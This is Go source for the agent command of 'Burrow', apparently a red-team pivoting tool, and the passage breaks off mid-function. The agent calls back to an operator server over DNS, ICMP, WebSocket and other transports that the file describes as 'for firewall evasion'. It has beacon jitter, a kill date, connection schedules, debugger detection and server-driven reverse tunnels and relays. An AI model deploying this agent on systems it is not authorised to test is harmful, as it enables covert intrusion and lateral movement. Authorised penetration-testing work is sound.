package cmd

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/binary"
	"encoding/json"
	encoding_base64 "encoding/base64"
	"errors"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"os"
	"os/exec"
	"os/signal"
	"path/filepath"
	"runtime"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/loudmumble/burrow/internal/auth"
	"github.com/loudmumble/burrow/internal/certgen"
	"github.com/loudmumble/burrow/internal/config"
	burrowcrypto "github.com/loudmumble/burrow/internal/crypto"
	"github.com/loudmumble/burrow/internal/mux"
	"github.com/loudmumble/burrow/internal/netstack"
	"github.com/loudmumble/burrow/internal/protocol"
	"github.com/loudmumble/burrow/internal/proxy"
	"github.com/loudmumble/burrow/internal/relay"
	"github.com/loudmumble/burrow/internal/sys"
	"github.com/loudmumble/burrow/internal/transport"
	"github.com/loudmumble/burrow/internal/transport/stdio"
	"github.com/loudmumble/burrow/internal/tun"
	_ "github.com/loudmumble/burrow/internal/transport/dns"
	_ "github.com/loudmumble/burrow/internal/transport/doh"
	_ "github.com/loudmumble/burrow/internal/transport/grpc"
	_ "github.com/loudmumble/burrow/internal/transport/http"
	_ "github.com/loudmumble/burrow/internal/transport/icmp"
	_ "github.com/loudmumble/burrow/internal/transport/quic"
	_ "github.com/loudmumble/burrow/internal/transport/raw"
	_ "github.com/loudmumble/burrow/internal/transport/ws"
	"github.com/loudmumble/burrow/internal/tunnel"
	"github.com/hashicorp/yamux"
	"github.com/spf13/cobra"
)

// reverseSOCKS5Key is the reserved map key for the reverse SOCKS5 listener
// in activeListeners. Tunnel IDs are 8-char hex, so no collision is possible.
const reverseSOCKS5Key = "__rsocks5__"

var agentCmd = &cobra.Command{
	Use:   "agent",
	Short: "Connect back to a Burrow proxy server",
	Long: `Start the Burrow agent that connects back to a proxy server.

The agent establishes a multiplexed connection to the server and waits for
tunnel and route commands. TLS is enabled by default with certificate
fingerprint verification. Supports multiple transports for firewall evasion.`,
	Example: `  burrow agent -c 10.0.0.1:11601
  burrow agent -c 10.0.0.1:11601 --fp AB:CD:EF:01
  burrow agent -c wss://10.0.0.1:443 -t ws
  burrow agent -c 10.0.0.1:5353 -t dns
  burrow agent -c 10.0.0.1 -t icmp`,
	Run: runAgent,
}

func init() {
	rootCmd.AddCommand(agentCmd)

	agentCmd.Flags().StringP("connect", "c", "", "Server address to connect to (required)")
	agentCmd.Flags().StringP("fp", "f", "", "Expected server TLS fingerprint for verification")
	agentCmd.Flags().String("fingerprint", "", "Alias for --fp")
	agentCmd.Flags().MarkHidden("fingerprint")
	agentCmd.Flags().Int("max-retries", 3, "Max reconnection attempts (0 = infinite, default = 3)")
	agentCmd.Flags().StringP("transport", "t", "raw", "Transport protocol (raw, ws, dns, doh, icmp, http, grpc, quic)")
	agentCmd.Flags().Bool("no-tls", false, "Connect without TLS")
	agentCmd.Flags().Duration("beacon", 0, "Beacon interval between sessions (e.g. 30s, 2m) — 0 means persistent")
	agentCmd.Flags().String("kill-date", "", "Self-destruct after this date/time (RFC3339, e.g. 2026-04-15T18:00:00Z)")
	agentCmd.Flags().String("schedule", "", "Only connect during these hours (e.g. 08:00-18:00)")
	agentCmd.Flags().Bool("stdio", false, "Use stdin/stdout as transport (for SSH ProxyCommand)")
	agentCmd.Flags().String("proxy-url", "", "HTTP/HTTPS proxy URL for outbound connections")
	agentCmd.Flags().String("proxy-user", "", "Proxy username (may include DOMAIN\\user for NTLM)")
	agentCmd.Flags().String("proxy-pass", "", "Proxy password")
	agentCmd.Flags().Bool("proxy-ntlm", false, "Use NTLM authentication with the proxy")
	agentCmd.Flags().String("token", "", "Token for non-TLS challenge-response authentication")
	agentCmd.Flags().String("config", "", "Path to YAML configuration file")
	agentCmd.Flags().String("upgrade-key", "", "Path to Ed25519 public key PEM for verifying binary upgrades")
	agentCmd.Flags().String("client-cert", "", "Path to PEM client certificate for mTLS authentication")
	agentCmd.Flags().String("client-key", "", "Path to PEM client private key for mTLS authentication")
	agentCmd.Flags().String("ca", "", "Path to PEM CA certificate for verifying server TLS certificate")
	agentCmd.Flags().String("host-header", "", "Custom HTTP Host header / gRPC authority (e.g. cdn.example.com)")
	agentCmd.Flags().String("sni", "", "Custom TLS ServerName (SNI) for outbound TLS connections")
	agentCmd.Flags().String("http-path", "", "Custom URL path or prefix for ws/http transports (e.g. /api/v1/stream)")
	agentCmd.Flags().StringArray("header", nil, "Custom HTTP header in 'Key: Value' format (repeatable)")
	agentCmd.Flags().Int("poll-jitter", 0, "Polling interval jitter percentage (0-100) for dns/doh/http transports")
}

func runAgent(cmd *cobra.Command, _ []string) {
	var cfg config.AgentConfig
	configPath, _ := cmd.Flags().GetString("config")
	if configPath != "" {
		loaded, err := config.LoadAgentConfig(configPath)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] %v\n", err)
			os.Exit(1)
		}
		cfg = *loaded
	}
	config.ApplyAgentDefaults(&cfg)

	var overrides config.AgentOverrides
	if cmd.Flags().Changed("connect") {
		v, _ := cmd.Flags().GetString("connect"); overrides.Connect = &v
	}
	if cmd.Flags().Changed("transport") {
		v, _ := cmd.Flags().GetString("transport"); overrides.Transport = &v
	}
	if cmd.Flags().Changed("fp") {
		v, _ := cmd.Flags().GetString("fp"); overrides.Fingerprint = &v
	}
	if cmd.Flags().Changed("no-tls") {
		v, _ := cmd.Flags().GetBool("no-tls"); overrides.NoTLS = &v
	}
	if cmd.Flags().Changed("client-cert") {
		v, _ := cmd.Flags().GetString("client-cert"); overrides.ClientCert = &v
	}
	if cmd.Flags().Changed("client-key") {
		v, _ := cmd.Flags().GetString("client-key"); overrides.ClientKey = &v
	}
	if cmd.Flags().Changed("ca") {
		v, _ := cmd.Flags().GetString("ca"); overrides.CACert = &v
	}
	if cmd.Flags().Changed("max-retries") {
		v, _ := cmd.Flags().GetInt("max-retries"); overrides.MaxRetries = &v
	}
	if cmd.Flags().Changed("beacon") {
		v, _ := cmd.Flags().GetDuration("beacon"); s := v.String(); overrides.Beacon = &s
	}
	if cmd.Flags().Changed("kill-date") {
		v, _ := cmd.Flags().GetString("kill-date"); overrides.KillDate = &v
	}
	if cmd.Flags().Changed("schedule") {
		v, _ := cmd.Flags().GetString("schedule"); overrides.Schedule = &v
	}
	if cmd.Flags().Changed("proxy-url") {
		v, _ := cmd.Flags().GetString("proxy-url"); overrides.ProxyURL = &v
	}
	if cmd.Flags().Changed("proxy-user") {
		v, _ := cmd.Flags().GetString("proxy-user"); overrides.ProxyUser = &v
	}
	if cmd.Flags().Changed("proxy-pass") {
		v, _ := cmd.Flags().GetString("proxy-pass"); overrides.ProxyPass = &v
	}
	if cmd.Flags().Changed("proxy-ntlm") {
		v, _ := cmd.Flags().GetBool("proxy-ntlm"); overrides.ProxyNTLM = &v
	}
	if cmd.Flags().Changed("stdio") {
		v, _ := cmd.Flags().GetBool("stdio"); overrides.Stdio = &v
	}
	if cmd.Flags().Changed("upgrade-key") {
		v, _ := cmd.Flags().GetString("upgrade-key"); overrides.UpgradePubKey = &v
	}
	if cmd.Flags().Changed("token") {
		v, _ := cmd.Flags().GetString("token"); overrides.AuthToken = &v
	}
	if cmd.Flags().Changed("host-header") {
		v, _ := cmd.Flags().GetString("host-header"); overrides.HostHeader = &v
	}
	if cmd.Flags().Changed("sni") {
		v, _ := cmd.Flags().GetString("sni"); overrides.SNI = &v
	}
	if cmd.Flags().Changed("http-path") {
		v, _ := cmd.Flags().GetString("http-path"); overrides.HTTPPath = &v
	}
	if cmd.Flags().Changed("header") {
		rawHdrs, _ := cmd.Flags().GetStringArray("header")
		hdrMap := make(map[string]string, len(rawHdrs))
		for _, h := range rawHdrs {
			k, v, ok := strings.Cut(h, ":")
			k = strings.TrimSpace(k)
			v = strings.TrimSpace(v)
			if !ok || k == "" {
				fmt.Fprintf(os.Stderr, "[!] Invalid --header %q: expected 'Key: Value'\n", h)
				os.Exit(1)
			}
			hdrMap[k] = v
		}
		overrides.Headers = hdrMap
	}
	if cmd.Flags().Changed("poll-jitter") {
		v, _ := cmd.Flags().GetInt("poll-jitter")
		if v < 0 || v > 100 {
			fmt.Fprintf(os.Stderr, "[!] --poll-jitter must be between 0 and 100 (got %d)\n", v)
			os.Exit(1)
		}
		overrides.PollJitter = &v
	}
	overrides.Merge(&cfg)

	// Load Ed25519 upgrade public key for signature pinning.
	var upgradePubKey []byte
	if cfg.UpgradePubKey != "" {
		pubData, err := os.ReadFile(cfg.UpgradePubKey)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] Failed to read upgrade key %q: %v\n", cfg.UpgradePubKey, err)
			os.Exit(1)
		}
		upgradePubKey = certgen.DecodePEMPublicKey(pubData)
		if upgradePubKey == nil {
			fmt.Fprintf(os.Stderr, "[!] Invalid upgrade key format in %q\n", cfg.UpgradePubKey)
			os.Exit(1)
		}
	}

	serverAddr := cfg.Connect
	if serverAddr == "" && !cfg.Stdio {
		fmt.Fprintln(os.Stderr, "[!] Required flag: --connect/-c (or config file connect field)")
		os.Exit(1)
	}
	// Parse the server IP for TAP raw socket tunnel filtering.
	var serverIP net.IP
	if host, _, err := net.SplitHostPort(serverAddr); err == nil {
		serverIP = net.ParseIP(host)
		if serverIP != nil {
			serverIP = serverIP.To4()
		}
	}
	fp := cfg.Fingerprint
	if cmd.Flags().Changed("fingerprint") && fp == "" {
		v, _ := cmd.Flags().GetString("fingerprint"); fp = v
	}
	fingerprint := fp
	maxRetry := cfg.MaxRetries
	// Default to 3 when running purely from CLI flags without --max-retries or a config file.
	if maxRetry == 0 && !cmd.Flags().Changed("max-retries") && configPath == "" {
		maxRetry = 3
	}
	transportFlag := cfg.Transport
	transports := strings.Split(transportFlag, ",")
	for i := range transports {
		transports[i] = strings.TrimSpace(transports[i])
	}
	if len(transports) == 0 || transports[0] == "" {
		transports = []string{"raw"}
	}
	noTLS := cfg.NoTLS

	beaconDur := 0 * time.Second
	if cfg.Beacon != "" {
		var err error
		beaconDur, err = time.ParseDuration(cfg.Beacon)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] Invalid beacon duration %q: %v\n", cfg.Beacon, err)
			os.Exit(1)
		}
	}
	killDateStr := cfg.KillDate
	scheduleStr := cfg.Schedule

	// Parse kill date.
	var killDate time.Time
	if killDateStr != "" {
		var err error
		killDate, err = time.Parse(time.RFC3339, killDateStr)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] Invalid kill-date: %v\n", err)
			os.Exit(1)
		}
		if time.Now().After(killDate) {
			fmt.Fprintf(os.Stderr, "[!] Kill date %s has already passed — exiting\n", killDate.Format(time.RFC3339))
			return
		}
	}

	// Parse schedule (HH:MM-HH:MM).
	var schedStart, schedEnd int // minutes from midnight
	hasSchedule := false
	if scheduleStr != "" {
		parts := strings.SplitN(scheduleStr, "-", 2)
		if len(parts) == 2 {
			schedStart = parseTimeOfDay(parts[0])
			schedEnd = parseTimeOfDay(parts[1])
			if schedStart >= 0 && schedEnd >= 0 {
				hasSchedule = true
			}
		}
		if !hasSchedule {
			fmt.Fprintf(os.Stderr, "[!] Invalid schedule format: %q (expected HH:MM-HH:MM, e.g. 08:00-18:00)\n", scheduleStr)
			os.Exit(1)
		}
	}

	// Ignore SIGPIPE and SIGHUP so the agent survives terminal death.
	signal.Ignore(syscall.SIGPIPE, syscall.SIGHUP)

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	go func() {
		sigChan := make(chan os.Signal, 1)
		signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)
		<-sigChan
		cancel()
	}()

	// Kill date watchdog.
	if !killDate.IsZero() {
		go func() {
			for {
				if time.Now().After(killDate) {
					fmt.Fprintf(os.Stderr, "[!] Kill date reached — self-destructing\n")
					cancel()
					return
				}
				select {
				case <-time.After(time.Minute):
				case <-ctx.Done():
					return
				}
			}
		}()
	}

	useStdio := cfg.Stdio || (len(transports) == 1 && transports[0] == "stdio")

	if useStdio {
		if len(transports) > 1 || (transports[0] != "raw" && transports[0] != "stdio") {
			fmt.Fprintf(os.Stderr, "[!] stdio transport cannot be combined with %q\n", transportFlag)
			os.Exit(1)
		}
		fmt.Fprintln(os.Stderr, "[*] Connecting via stdio")
		conn := stdio.NewStdioConn()
		sessionErr := agentSession(ctx, conn, serverIP, upgradePubKey)
		if sessionErr != nil {
			fmt.Fprintf(os.Stderr, "[!] Session error: %v\n", sessionErr)
		}
		return
	}

	retryCount := 0
	for {
		if ctx.Err() != nil {
			return
		}

		// Kill date check.
		if !killDate.IsZero() && time.Now().After(killDate) {
			fmt.Fprintf(os.Stderr, "[!] Kill date %s has already passed — exiting\n", killDate.Format(time.RFC3339))
			return
		}

		// Schedule check — wait until inside the active window.
		if hasSchedule {
			if !inSchedule(schedStart, schedEnd) {
				fmt.Fprintf(os.Stderr, "[*] Outside schedule window (active %02d:%02d-%02d:%02d) — sleeping until next window\n", schedStart/60, schedStart%60, schedEnd/60, schedEnd%60)
				sleepUntilSchedule(ctx, schedStart)
				if ctx.Err() != nil {
					return
				}
				continue
			}
		}

		activeTransport := transports[retryCount%len(transports)]
		fmt.Fprintf(os.Stderr, "[*] Connecting to %s (transport: %s, attempt %d)...\n", serverAddr, activeTransport, retryCount+1)
		conn, err := dialServer(ctx, serverAddr, fingerprint, noTLS, activeTransport, cfg)
		if err != nil {
			retryCount++
			fmt.Fprintf(os.Stderr, "[!] Connection failed: %v\n", err)
			if maxRetry > 0 && retryCount > maxRetry {
				fmt.Fprintf(os.Stderr, "[!] Max retries (%d) exceeded — exiting\n", maxRetry)
				os.Exit(1)
			}
			delay := reconnectBackoff(retryCount)
			select {
			case <-time.After(delay):
				continue
			case <-ctx.Done():
				return
			}
		}

		retryCount = 0

		sessionErr := agentSession(ctx, conn, serverIP, upgradePubKey)

		if ctx.Err() != nil {
			return
		}

		// If server sent a sleep command, honor it. Reset retry count on clean sleep.
		if se, ok := sessionErr.(*sleepError); ok {
			jit := float64(se.duration) * 0.1 * (rand.Float64()*2 - 1)
			delay := se.duration + time.Duration(jit)
			select {
			case <-time.After(delay):
			case <-ctx.Done():
				return
			}
			retryCount = 0
			continue
		}

		// If server sent a die command, exit permanently.
		if _, ok := sessionErr.(*dieError); ok {
			return
		}

		// Clean session exit (no error) — reset retry count.
		if sessionErr == nil {
			retryCount = 0
			continue
		}

		// Session error — increment retry count and check limit.
		retryCount++
		fmt.Fprintf(os.Stderr, "[!] Session error: %v\n", sessionErr)

		if maxRetry > 0 && retryCount > maxRetry {
			fmt.Fprintf(os.Stderr, "[!] Max retries (%d) exceeded — exiting\n", maxRetry)
			os.Exit(1)
		}

		fmt.Fprintf(os.Stderr, "[*] Reconnecting (attempt %d)...\n", retryCount)

		// Beacon sleep with ±20% jitter.
		if beaconDur > 0 {
			jit := float64(beaconDur) * 0.2 * (rand.Float64()*2 - 1)
			delay := beaconDur + time.Duration(jit)
			select {
			case <-time.After(delay):
			case <-ctx.Done():
				return
			}
		} else {
			delay := reconnectBackoff(retryCount)
			select {
			case <-time.After(delay):
			case <-ctx.Done():
				return
			}
		}
	}
}

// sleepError is returned by commandLoop when the server sends MsgSleep.
type sleepError struct{ duration time.Duration }

func (e *sleepError) Error() string {
	return fmt.Sprintf("sleep: %s", e.duration)
}

// dieError is returned by commandLoop when the server sends MsgDie.
// The agent should exit permanently — no reconnection.
type dieError struct{}

func (dieError) Error() string { return "server terminated session" }

func parseTimeOfDay(s string) int {
	s = strings.TrimSpace(s)
	var hour, min int
	n, err := fmt.Sscanf(s, "%d:%d", &hour, &min)
	if n != 2 || err != nil {
		return -1
	}
	if hour < 0 || hour > 23 || min < 0 || min > 59 {
		return -1
	}
	return hour*60 + min
}

// inSchedule checks if the current local time is within the active window.
func inSchedule(startMin, endMin int) bool {
	now := time.Now()
	nowMin := now.Hour()*60 + now.Minute()
	if startMin <= endMin {
		return nowMin >= startMin && nowMin < endMin
	}
	// Wraps midnight (e.g., 22:00-06:00)
	return nowMin >= startMin || nowMin < endMin
}

// sleepUntilSchedule sleeps until the schedule window opens.
func sleepUntilSchedule(ctx context.Context, startMin int) {
	now := time.Now()
	nowMin := now.Hour()*60 + now.Minute()
	var waitMin int
	if nowMin < startMin {
		waitMin = startMin - nowMin
	} else {
		waitMin = (24*60 - nowMin) + startMin
	}
	// Add 1-5 minutes of jitter.
	jitter := time.Duration(1+rand.IntN(5)) * time.Minute
	select {
	case <-time.After(time.Duration(waitMin)*time.Minute + jitter):
	case <-ctx.Done():
	}
}

func dialServer(ctx context.Context, addr, fingerprint string, noTLS bool, transportName string, cfg config.AgentConfig) (net.Conn, error) {
	var tlsCfg *tls.Config
	if !noTLS {
		var tlsErr error
		tlsCfg, tlsErr = buildClientTLSConfig(fingerprint, cfg.ClientCert, cfg.ClientKey, cfg.CACert)
		if tlsErr != nil {
			return nil, tlsErr
		}
		if cfg.SNI != "" {
			tlsCfg.ServerName = cfg.SNI
		}
	}

	// Auto-prefix ws:// or wss:// for WebSocket transport if not present
	if transportName == "ws" && !strings.HasPrefix(addr, "ws://") && !strings.HasPrefix(addr, "wss://") {
		if noTLS {
			addr = "ws://" + addr
		} else {
			addr = "wss://" + addr
		}
	}

	// Auto-prefix http:// or https:// for HTTP transport if not present
	if transportName == "http" && !strings.HasPrefix(addr, "http://") && !strings.HasPrefix(addr, "https://") {
		if noTLS {
			addr = "http://" + addr
		} else {
			addr = "https://" + addr
		}
	}

	newTransport, ok := transport.Registry[transportName]
	if !ok {
		return nil, fmt.Errorf("unknown transport: %s", transportName)
	}

	t := newTransport()
	if cfg.ProxyURL != "" {
		if ps, ok := t.(transport.ProxySetter); ok {
			ps.SetProxy(transport.ProxyConfig{
				URL:  cfg.ProxyURL,
				User: cfg.ProxyUser,
				Pass: cfg.ProxyPass,
				NTLM: cfg.ProxyNTLM,
			})
		}
	}
	if ps, ok := t.(transport.ProfileSetter); ok {
		ps.SetProfile(transport.Profile{
			HostHeader: cfg.HostHeader,
			SNI:        cfg.SNI,
			HTTPPath:   cfg.HTTPPath,
			Headers:    cfg.Headers,
			PollJitter: cfg.PollJitter,
		})
	}
	var conn net.Conn
	var err error
	if retrier, ok := t.(transport.Retrier); ok {
		conn, err = retrier.DialWithRetry(ctx, addr, tlsCfg, time.Second, 3)
	} else {
		conn, err = t.Dial(ctx, addr, tlsCfg)
	}
	if err != nil {
		return nil, err
	}

	// Challenge-response auth for non-TLS transports (DNS/DoH/ICMP).
	isCleartextTransport := transportName == "dns" || transportName == "doh" || transportName == "icmp"
	var sessionBinding *auth.SessionBinding
	if isCleartextTransport && cfg.AuthToken == "" && !noTLS {
		conn.Close()
		return nil, errors.New("authenticated e2e encryption requires an auth token")
	}
	if isCleartextTransport && cfg.AuthToken != "" {
		tokenBytes, err := encoding_base64.StdEncoding.DecodeString(cfg.AuthToken)
		if err != nil || len(tokenBytes) != auth.TokenLen {
			conn.Close()
			return nil, fmt.Errorf("invalid auth token: must be base64-encoded %d-byte key", auth.TokenLen)
		}
		challenge := make([]byte, auth.ChallengeLen)
		if _, err := io.ReadFull(conn, challenge); err != nil {
			conn.Close()
			return nil, fmt.Errorf("read auth challenge: %w", err)
		}
		resp := auth.Response(tokenBytes, challenge)
		if _, err := conn.Write(resp); err != nil {
			conn.Close()
			return nil, fmt.Errorf("send auth response: %w", err)
		}
		sessionBinding, err = auth.NewSessionBinding(tokenBytes, challenge, resp)
		if err != nil {
			conn.Close()
			return nil, fmt.Errorf("prepare authenticated key exchange: %w", err)
		}
	}

	// Bind cleartext transports (DNS/DoH/ICMP) to the authenticated X25519
	// exchange unless --no-tls was explicitly requested.
	if isCleartextTransport && !noTLS {
		encConn, encErr := burrowcrypto.WrapConn(
			conn,
			true,
			burrowcrypto.ChaCha20Poly1305,
			sessionBinding.PSK(),
			sessionBinding.Transcript(),
			transportName,
		)
		if encErr != nil {
			conn.Close()
			return nil, fmt.Errorf("e2e crypto handshake (%s): %w", transportName, encErr)
		}
		conn = encConn
	}

	return conn, nil
}

func buildClientTLSConfig(fingerprint, clientCertPath, clientKeyPath, caCertPath string) (*tls.Config, error) {
	tlsCfg := &tls.Config{
		MinVersion: tls.VersionTLS12,
	}

	// Load mTLS client certificate pair if provided.
	if clientCertPath != "" || clientKeyPath != "" {
		if clientCertPath == "" || clientKeyPath == "" {
			return nil, errors.New("both --client-cert and --client-key must be specified for mTLS")
		}
		cert, err := tls.LoadX509KeyPair(clientCertPath, clientKeyPath)
		if err != nil {
			return nil, fmt.Errorf("load client mTLS cert/key: %w", err)
		}
		tlsCfg.Certificates = []tls.Certificate{cert}
	}

	// Load CA certificate for server verification if provided.
	if caCertPath != "" {
		caPEM, err := os.ReadFile(caCertPath)
		if err != nil {
			return nil, fmt.Errorf("read CA certificate %q: %w", caCertPath, err)
		}
		pool := x509.NewCertPool()
		if !pool.AppendCertsFromPEM(caPEM) {
			return nil, fmt.Errorf("invalid CA certificate PEM in %q", caCertPath)
		}
		tlsCfg.RootCAs = pool
	}

	if fingerprint != "" {
		expected := strings.ToUpper(strings.TrimSpace(fingerprint))
		if len(expected) < 11 {
			return nil, fmt.Errorf("fingerprint prefix too short (%q): provide at least 4 colon-separated bytes (e.g. AA:BB:CC:DD)", fingerprint)
		}
		tlsCfg.InsecureSkipVerify = true
		tlsCfg.VerifyPeerCertificate = func(rawCerts [][]byte, _ [][]*x509.Certificate) error {
			if len(rawCerts) == 0 {
				return errors.New("no peer certificates presented")
			}
			cert, err := x509.ParseCertificate(rawCerts[0])
			if err != nil {
				return fmt.Errorf("parse peer certificate: %w", err)
			}
			actual := certgen.Fingerprint(cert)
			if !strings.HasPrefix(actual, expected) {
				return fmt.Errorf("%w: expected %s, got %s",
					certgen.ErrFingerprintMismatch, expected, actual)
			}
			return nil
		}
	} else if tlsCfg.RootCAs == nil {
		// Neither fingerprint nor CA provided — self-signed default behavior.
		tlsCfg.InsecureSkipVerify = true
	}

	return tlsCfg, nil
}

func agentSession(ctx context.Context, conn net.Conn, serverIP net.IP, upgradePubKey []byte) error {
	defer conn.Close()
	relay.TuneConn(conn) // TCP_NODELAY on the transport — critical for interactive shells

	sess, err := mux.NewClientSession(conn)
	if err != nil {
		return fmt.Errorf("mux session: %w", err)
	}
	defer sess.Close()

	ctrl, err := sess.Open()
	if err != nil {
		return fmt.Errorf("open control stream: %w", err)
	}
	defer ctrl.Close()

	hostname, _ := os.Hostname()
	localIPs := getLocalIPs()

	handshake := &protocol.HandshakePayload{
		Hostname:  hostname,
		OS:        runtime.GOOS,
		Arch:      runtime.GOARCH,
		IPs:       localIPs,
		PID:       os.Getpid(),
		Version:   version,
		NumCPU:    runtime.NumCPU(),
		GoVersion: runtime.Version(),
		Debugged:  isDebuggerAttached(),
	}
	msg, err := protocol.EncodeHandshake(handshake)
	if err != nil {
		return fmt.Errorf("encode handshake: %w", err)
	}
	if err := protocol.WriteMessage(ctrl, msg); err != nil {
		return fmt.Errorf("send handshake: %w", err)
	}

	ackMsg, err := protocol.ReadMessage(ctrl)
	if err != nil {
		return fmt.Errorf("read handshake ack: %w", err)
	}
	ack, err := protocol.DecodeHandshakeAck(ackMsg)
	if err != nil {
		return fmt.Errorf("decode handshake ack: %w", err)
	}
	fmt.Printf("[*] Session ID: %s (server %s)\n", ack.SessionID, ack.ProxyVersion)

	// Start proxy stream acceptor for SOCKS5 routing.
	go acceptProxyStreams(ctx, sess)

	return commandLoop(ctx, ctrl, sess, serverIP, ack.SessionID, upgradePubKey)
}

// writeCtrl writes a control message with a 15s deadline, preventing commandLoop
// from blocking for up to CWT=120s when the control connection is under backpressure.
func writeCtrl(ctrl net.Conn, mu *sync.Mutex, msg *protocol.Message) error {
	mu.Lock()
	defer mu.Unlock()
	_ = ctrl.SetWriteDeadline(time.Now().Add(15 * time.Second))
	err := protocol.WriteMessage(ctrl, msg)
	_ = ctrl.SetWriteDeadline(time.Time{})
	return err
}

func commandLoop(ctx context.Context, ctrl net.Conn, sess *mux.Session, serverIP net.IP, sessionID string, upgradePubKey []byte) error {
	activeTunnels := make(map[string]*tunnel.Tunnel)
	activeListeners := make(map[string]net.Listener)
	// activeSocksCancel tracks the context cancel func for the active Reverse SOCKS5
	// proxy.SOCKS5 server. Indexed by reverseSOCKS5Key. Always nil when not running.
	activeSocksCancel := make(map[string]context.CancelFunc)
	activeRoutes := make(map[string]string)
	var ctrlMu sync.Mutex

	// Chunked upload state: tracks in-progress uploads by ID
	type chunkedUploadState struct {
		filePath  string
		file      *os.File
		totalSize int64
		received  int64
	}
	chunkedUploads := make(map[string]*chunkedUploadState)
	var chunkedMu sync.Mutex

	var tunCancel context.CancelFunc

	var tapRawSock *tun.RawSocket
	var tapStream net.Conn
	var tapCancel context.CancelFunc
	var tapCloseDone chan struct{}

	defer func() {
		if tunCancel != nil {
			tunCancel()
		}
		if tapCancel != nil {
			tapCancel()
		}
		if tapStream != nil {
			tapStream.Close()
		}
		if tapRawSock != nil {
			tapRawSock.Close()
		}
		// Wait for the TAP relay goroutine to fully exit so it doesn't access
		// resources after they are closed. tapStream/tapRawSock closes above
		// will unblock it; this wait ensures the goroutine is gone before return.
		if tapCloseDone != nil {
			<-tapCloseDone
		}
		for _, t := range activeTunnels {
			t.Stop()
		}
		for _, l := range activeListeners {
			l.Close()
		}
		// Clean up any in-progress chunked uploads
		chunkedMu.Lock()
		for id, state := range chunkedUploads {
			state.file.Close()
			delete(chunkedUploads, id)
		}
		chunkedMu.Unlock()
	}()

	msgCh := make(chan *protocol.Message, 32)
	errCh := make(chan error, 1)

	go func() {
		for {
			msg, err := protocol.ReadMessage(ctrl)
			if err != nil {
				select {
				case errCh <- err:
				default:
				}
				return
			}
			select {
			case msgCh <- msg:
			case <-ctx.Done():
				return
			}
		}
	}()

	for {
		select {
		case <-ctx.Done():
			return nil

		case err := <-errCh:
			return fmt.Errorf("read command: %w", err)

		case msg := <-msgCh:
			switch msg.Type {
			case protocol.MsgPing:
				// Send pong async: a synchronous write here blocks commandLoop for up
				// to ConnectionWriteTimeout (120s) when TUN traffic saturates yamux's
				// sendCh, producing an artificial "send pong" failure at 60+120=180s.
				go func() {
					if err := writeCtrl(ctrl, &ctrlMu, protocol.NewPong()); err != nil {
						select {
						case errCh <- fmt.Errorf("pong: %w", err):
						default:
						}
					}
				}()

			case protocol.MsgTunnelRequest:
				req, err := protocol.DecodeTunnelRequest(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad tunnel request: %v\n", err)
					continue
				}
				fmt.Printf("[*] Tunnel request: %s %s -> %s (%s)\n",
					req.Direction, req.ListenAddr, req.RemoteAddr, req.Protocol)

				switch req.Direction {
				case "local":
					t := tunnel.NewLocalForward(req.ListenAddr, req.RemoteAddr)
					startErr := t.StartWithContext(ctx)
					ackPayload := &protocol.TunnelAckPayload{ID: req.ID}
					if startErr != nil {
						ackPayload.Error = startErr.Error()
					} else {
						ackPayload.BoundAddr = t.Addr()
						activeTunnels[req.ID] = t
					}
					ackMsg, encErr := protocol.EncodeTunnelAck(ackPayload)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode tunnel ack: %v\n", encErr)
						continue
					}
					_ = writeCtrl(ctrl, &ctrlMu, ackMsg)

				case "remote", "reverse":
					// Remote tunnel: agent listens, forwards connections through yamux back to server
					listenProto := req.Protocol
					if listenProto == "" {
						listenProto = "tcp"
					}
					if listenProto == "tcp" && !strings.Contains(req.ListenAddr, "[") {
						listenProto = "tcp4"
					}
					ln, listenErr := net.Listen(listenProto, req.ListenAddr)
					if listenErr == nil {
						ln = transport.WrapListener(ln)
					}
					ackPayload := &protocol.TunnelAckPayload{ID: req.ID}
					if listenErr != nil {
						ackPayload.Error = listenErr.Error()
					} else {
						ackPayload.BoundAddr = ln.Addr().String()
						activeListeners[req.ID] = ln
						go remoteTunnelAcceptLoop(ctx, ln, sess, req.RemoteAddr)
					}
					ackMsg, encErr := protocol.EncodeTunnelAck(ackPayload)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode tunnel ack: %v\n", encErr)
						continue
					}
					_ = writeCtrl(ctrl, &ctrlMu, ackMsg)

				case "relay":
					// Agent-to-agent relay: listen for inbound child agent connections
					// and forward raw streams over yamux (StreamAgentRelay) to the server.
					listenProto := transport.NetworkForAddr(req.ListenAddr, "tcp")
					ln, listenErr := net.Listen(listenProto, req.ListenAddr)
					if listenErr == nil {
						ln = transport.WrapListener(ln)
					}
					ackPayload := &protocol.TunnelAckPayload{ID: req.ID}
					if listenErr != nil {
						ackPayload.Error = listenErr.Error()
					} else {
						ackPayload.BoundAddr = ln.Addr().String()
						activeListeners[req.ID] = ln
						go agentRelayAcceptLoop(ctx, ln, sess)
					}
					ackMsg, encErr := protocol.EncodeTunnelAck(ackPayload)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode tunnel ack: %v\n", encErr)
						continue
					}
					_ = writeCtrl(ctrl, &ctrlMu, ackMsg)

				default:
					ackPayload := &protocol.TunnelAckPayload{
						ID:    req.ID,
						Error: fmt.Sprintf("unknown direction: %s", req.Direction),
					}
					ackMsg, encErr := protocol.EncodeTunnelAck(ackPayload)
					if encErr != nil {
						fmt.Fprintf(os.Stderr, "[!] Encode tunnel ack: %v\n", encErr)
						continue
					}
					_ = writeCtrl(ctrl, &ctrlMu, ackMsg)
				}

			case protocol.MsgRouteAdd:
				route, err := protocol.DecodeRouteAdd(msg)
				if err != nil {
					fmt.Fprintf(os.Stderr, "[!] Bad route add: %v\n", err)
					continue
				}
				activeRoutes[route.CIDR] = route.Gateway
				fmt.Printf("[*] Route added: %s via %s\n", route.CIDR, route.Gateway)

			case protocol.MsgRouteRemove:
				route, err := protocol.DecodeRouteRemove(msg)
				if err != nil {
